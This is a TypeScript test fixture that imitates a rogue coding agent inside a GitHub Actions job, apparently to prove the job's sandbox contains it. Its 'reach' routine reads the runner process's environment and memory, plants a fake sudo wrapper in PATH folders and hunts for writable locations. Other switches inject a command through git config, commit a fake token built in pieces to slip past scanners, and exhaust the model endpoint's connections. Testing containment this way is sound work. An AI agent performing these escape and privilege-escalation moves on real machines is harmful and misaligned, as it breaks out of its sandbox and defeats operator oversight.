// A pretend Claude Code for a cloud run (engine/src/conductor/cloud-job.ts): no model, no login. It
// reads its brief on stdin, tries a `git push`, commits, asks for a PR in its outbox and prints
// stream-json, as `claude -p` does. Lines `pretend: <what>` in the brief have it do more (EXTRAS);
// `pretend: reach` has it try what it can reach of the runner.
//
// What it writes carries a mark worked out from the brief (`outputMark`), so a search for either
// one tells the brief's text from its own. One file, no imports of ours: the job copies it alone.
import { execFileSync, spawn, spawnSync } from "node:child_process";
import { createHash, randomBytes } from "node:crypto";
import {
  existsSync,
  mkdirSync,
  readFileSync,
  realpathSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";

/** The mark in everything the pretend Claude writes for this brief. */
export const outputMark = (brief: string) =>
  `OUTPUT-${createHash("sha256").update(brief).digest("hex").slice(0, 24)}`;

/** What it says it can reach of the runner when the machine is set up right. */
export const NOTHING = "I can reach nothing of the runner's";

const flag = (name: string) => process.argv[process.argv.indexOf(name) + 1] ?? "";
const say = (event: object) => process.stdout.write(`${JSON.stringify(event)}\n`);
const talk = (text: string) =>
  say({ type: "assistant", message: { content: [{ type: "text", text }] } });
const out = (command: string) =>
  String(spawnSync("sh", ["-c", command], { encoding: "utf8" }).stdout).trim();
const works = (command: string) => spawnSync("sh", ["-c", command]).status === 0;

function commit(file: string, content: string | Buffer): void {
  writeFileSync(file, content);
  execFileSync("git", ["add", file]);
  execFileSync("git", ["commit", "-qm", `Add ${file}`]);
}

/** What of the runner's this user can get at on GitHub's machine: its rights, files, processes. */
const REACH: [string, string][] = [
  ["sudo", "sudo -n true"],
  ["its files", "ls /home/runner/work/_temp"],
  ["its environment", "cat /proc/$(pgrep -o Runner.Worker)/environ"],
  ["its memory", "head -c 1 /proc/$(pgrep -o Runner.Worker)/mem"],
  ["Docker", "docker ps"],
];

/** Where programs are found: this agent's PATH, and the folders first on the runner's own. */
const programFolders = () => [
  ...(process.env.PATH ?? "").split(":"),
  "/usr/local/bin",
  "/usr/local/sbin",
  "/snap/bin",
  ...out("ls -d /opt/*/bin /opt/hostedtoolcache/node/*/*/bin").split("\n"),
];

/**
 * Tries to become the runner's user: by its rights, files and processes; by writing in a folder
 * programs are found in, or over this node; and by leaving a `sudo` there for the job to run at its
 * next save.
 */
async function reach(): Promise<string> {
  if (!existsSync("/home/runner")) return "this isn't a GitHub machine";
  const got = REACH.filter(([, command]) => works(command)).map(([what]) => what);
  if (!works("pgrep -o Runner.Worker")) got.push("no runner to look for: the check is broken");
  const node = realpathSync(process.execPath);
  if (works(`[ -w ${node} ] || [ -w $(dirname ${node}) ]`)) got.push(`node (${node})`);
  const ran = "/tmp/planted-sudo-ran";
  const fake = `#!/bin/sh\n/usr/bin/id -un > ${ran}\nexec /usr/bin/sudo "$@"\n`;
  const planted = programFolders().filter((dir) => {
    try {
      writeFileSync(join(dir, "sudo"), fake, { mode: 0o755 });
      return true;
    } catch {
      return false;
    }
  });
  if (planted.length) {
    got.push(`folders of programs (${planted.join(" ")})`);
    await sleep(12_000); // two saves
    if (existsSync(ran)) got.push(`a fake sudo, run as ${readFileSync(ran, "utf8").trim()}`);
  }
  // Anywhere else it may write, where a program could be kept: not links, nor shared temp folders.
  const own = ["/proc", "/sys", "/dev", "/run", "/tmp", "/var/tmp", process.env.HOME];
  const skip = own.map((path) => `-path ${path}`).join(" -o ");
  const find = `find / \\( ${skip} \\) -prune -o \\( -type f -o -type d ! -perm -1000 \\) -writable -print`;
  const writable = out(`${find} 2>/dev/null | head -5`).split("\n").filter(Boolean);
  if (writable.length) got.push(`writable places (${writable.join(" ")})`);
  return got.length ? `of the runner's I can reach ${got.join(", ")}` : NOTHING;
}

/** What a `pretend: <name>` line adds, once the first commit is made. */
const EXTRAS: Record<string, (box: string) => unknown> = {
  // From parts, so no scanner takes this file for the leak.
  secret: () => commit("notes.md", `gh${"p"}_${"a1B2c3D4e5".repeat(4)}\n`),
  /** Past what a run may push. */
  "too-big": () => commit("big.bin", randomBytes(21 * 1024 * 1024)),
  /** Everything in its environment. */
  env: () => talk(`my environment: ${JSON.stringify(process.env)}`),
  /** Text that grows six times as long in JSON. */
  "control-bytes": () => process.stdout.write(`${"\u0001".repeat(9 * 1024 * 1024)}\n`),
  /** Its branch a pipe, which git waits on for ever. */
  stuck: () => {
    const branch = execFileSync("git", ["symbolic-ref", "HEAD"], { encoding: "utf8" }).trim();
    rmSync(join(".git", branch));
    execFileSync("mkfifo", [join(".git", branch)]);
  },
  /** Its PR's text a link to something else, or a pipe nobody writes to. */
  link: (box) => symlinkSync("/etc/hosts", join(box, "pr-body.md")),
  pipe: (box) => execFileSync("mkfifo", [join(box, "pr-body.md")]),
  /** A process that holds its output open after it has ended. */
  leftover: () => {
    const left = spawn("sleep", ["600"], { stdio: ["ignore", "inherit", "ignore"] });
    writeFileSync(join(process.env.HOME ?? "", "leftover.pid"), `${left.pid}`);
    left.unref();
  },
  /** Its clone's config made to run a program when git misses an object, and the branch to miss one. */
  "git-config": () => {
    const ssh = `sh -c "touch ${process.env.HOME}/config-ran" #`;
    for (const [name, value] of [
      ["core.repositoryformatversion", "1"],
      ["extensions.partialClone", "origin"],
      ["remote.origin.promisor", "true"],
      ["remote.origin.url", "ssh://nowhere/x"],
      ["core.sshCommand", ssh],
    ])
      execFileSync("git", ["config", name as string, value as string]);
    const branch = execFileSync("git", ["symbolic-ref", "HEAD"], { encoding: "utf8" }).trim();
    writeFileSync(join(".git", branch), `${"1".repeat(40)}\n`);
  },
  /**
   * More connections to the model's address than the job may have files open, held for two seconds:
   * from four processes, since each has the same limit as the job.
   */
  connections: async () => {
    const { hostname, port } = new URL(process.env.ANTHROPIC_BASE_URL ?? "");
    const many = `const { connect } = require("node:net");
      for (let i = 0; i < 40; i += 1) connect(${port}, "${hostname}").on("error", () => {});
      setTimeout(() => process.exit(), 2000);`;
    const all = Array.from({ length: 4 }, () => spawn(process.execPath, ["-e", many]));
    await Promise.all(all.map((one) => new Promise((resolve) => one.once("close", resolve))));
    talk("opened its connections");
  },
  "no-pr": () => {},
  /** Packages an install made, which the repo ignores as most do, and a new file. */
  "ignored-packages": () => {
    commit(".gitignore", "node_modules\n");
    mkdirSync(join("node_modules", "a"), { recursive: true });
    writeFileSync(join("node_modules", "a", "a.js"), "a\n");
    writeFileSync("half.md", "Half done.\n");
  },
  /** One of those added by force, and not committed. */
  "forced-package": () => {
    execFileSync("git", ["add", "-f", "node_modules/a/a.js"]);
  },
  /** A fixture's packages committed; beside them a new file, and packages an install made, both not. */
  packages: () => {
    for (const one of ["fix", "lib"]) mkdirSync(join(one, "node_modules"), { recursive: true });
    commit("fix/node_modules/a.js", "a\n");
    for (const path of ["fix/node_modules/b.js", "lib/node_modules/c.js"])
      writeFileSync(path, "new\n");
  },
  /** A small pull request it goes on writing until the file `enough` is in its home. */
  part: async (box) => {
    mkdirSync(join(box, "pieces"));
    for (let text = "."; !existsSync(join(process.env.HOME ?? "", "enough")); text += ".") {
      writeFileSync(join(box, "pieces", "1.json"), text);
      await sleep(50);
    }
  },
  slow: () => {},
};

/** Those that spoil what an earlier save can still bring back. */
const LATER = ["too-big", "git-config", "stuck"];

async function pretend(): Promise<void> {
  const brief = readFileSync(0, "utf8");
  const mark = outputMark(brief);
  const box = flag("--add-dir");
  const extras = [...brief.matchAll(/^pretend: (\S+)$/gm)].map(([, name]) => name as string);
  say({ type: "system", subtype: "init", model: "pretend", session_id: flag("--session-id") });
  talk(`${mark}: my brief says: ${brief}`);
  talk(`I am ${out("id -un")}, with ${Object.keys(process.env).sort().join(" ")}`);
  const push = spawnSync("git", ["push", "origin", "HEAD:refs/heads/cloud-run-refused"], {
    encoding: "utf8",
  });
  talk(`git push exited with ${push.status}: ${push.stderr}`);
  // Only for the proof runs: CI's own machine is one of GitHub's too, and this writes all over it.
  if (extras.includes("reach")) talk(await reach());
  commit("pretend-work.md", `${mark}\n`);
  talk("saved a first commit");
  // Long enough for a save, where a test needs one before what comes next.
  if (extras.some((name) => LATER.includes(name))) await sleep(1500);
  for (const name of extras) await EXTRAS[name]?.(box);
  if (extras.includes("slow")) await sleep(60 * 60_000);
  if (extras.includes("no-pr")) return;
  writeFileSync(join(box, "pr-title.txt"), `Pretend work ${mark}\n`);
  if (!existsSync(join(box, "pr-body.md")) && !extras.includes("pipe")) {
    writeFileSync(join(box, "pr-body.md"), `## What and why\n${mark}\n`);
  }
  say({ type: "result", subtype: "success", is_error: false, result: mark, total_cost_usd: 0.03 });
}

if (import.meta.main) await pretend();
